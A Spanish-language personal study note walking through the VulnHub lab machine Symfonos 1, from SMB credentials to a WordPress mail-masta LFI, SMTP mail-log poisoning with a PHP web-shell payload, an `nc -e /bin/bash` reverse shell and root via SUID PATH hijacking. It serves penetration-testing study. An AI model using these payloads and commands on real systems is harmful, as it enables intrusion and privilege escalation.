---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/symfonos-1,322/"
formato: máquina
leido: 
aliases:
  - VulnHub Symfonos 1
  - Symfonos 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-symfonos1

## De qué va

Máquina **Symfonos 1** de VulnHub (Linux, Fácil). Cadena **web → root**: SMB da la cred, un **LFI** de WordPress se escala por **log poisoning del correo (SMTP)**, y el root es **SUID con PATH hijack**.

## Cadena en una línea

SMB `anonymous` da pistas de pass → `smbclient` como `helios:qwerty` → `todo.txt` revela `/h3l105` → vhost `symfonos.local` → WordPress con plugin **mail-masta** (`count_of_send.php?pl=`) **LFI** → leo `/var/mail/helios` → **log poisoning por SMTP** (telnet :25, inyecto PHP en el cuerpo del mail a `helios`) → incluyo `/var/mail/helios&cmd=` → RCE `www-data` → SUID `/opt/statuscheck` llama `curl` relativo → **PATH hijacking** → `root`.

## Foothold — SMB → mail-masta LFI → SMTP poisoning

> **Técnica:** [[SMB - matriz de referencia]] · [[WordPress - plugins vulnerables]] · [[MOC - File inclusion]] · [[LFI - de lectura a RCE]] (variante `/var/mail`)
>
> 1. SMB anónimo → nota con posibles passwords; `smbclient //.../helios -U helios` (`qwerty`) → `todo.txt` → ruta `/h3l105` → vhost `symfonos.local`.
> 2. Plugin **mail-masta**: `.../count_of_send.php?pl=/etc/passwd` → **LFI**. `pl=/var/mail/helios` lee el buzón.
> 3. **Log poisoning SMTP:** `telnet <ip> 25`; `MAIL FROM:` / `RCPT TO: helios` / `DATA` → `<?php system($_GET['cmd']); ?>`. Luego `pl=/var/mail/helios&cmd=nc -e /bin/bash <ip> 443`.
> 4. **Confirma:** reverse shell `www-data`.

^foothold

## Root — SUID PATH hijacking

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID)
>
> 1. `find / -perm -4000 -user root` → `/opt/statuscheck`; `strings` → llama `curl` por **ruta relativa**.
> 2. `cd /tmp; echo '/bin/sh' > curl; chmod +x curl; export PATH=/tmp:$PATH; /opt/statuscheck`.
> 3. **Confirma:** shell root (o `chmod u+s /bin/bash; bash -p`).

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI - de lectura a RCE]] (vía `/var/mail`) · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-symfonos1`)
- [ ] Candidato a fila de matriz (`[[LFI - de lectura a RCE]]`): **envenenamiento vía SMTP/`/var/mail`** — inyectás PHP en el cuerpo del mail por telnet:25 y lo incluís desde el buzón del usuario. Variante poco vista frente a `access.log`.
- [ ] Candidato a fila de matriz (`[[WordPress - plugins vulnerables]]`): **mail-masta** LFI.

## Notas

La variante de log poisoning es la interesante: en vez de `access.log`, envenenás **`/var/mail/helios`** mandando un mail por SMTP (telnet:25) con PHP en el cuerpo, y lo incluís con el LFI. El root es el **PATH hijacking** repetido (SUID llamando `curl` por nombre, cruza con [[@vulnhub-ica1]], [[@vulnhub-darkhole1]]).
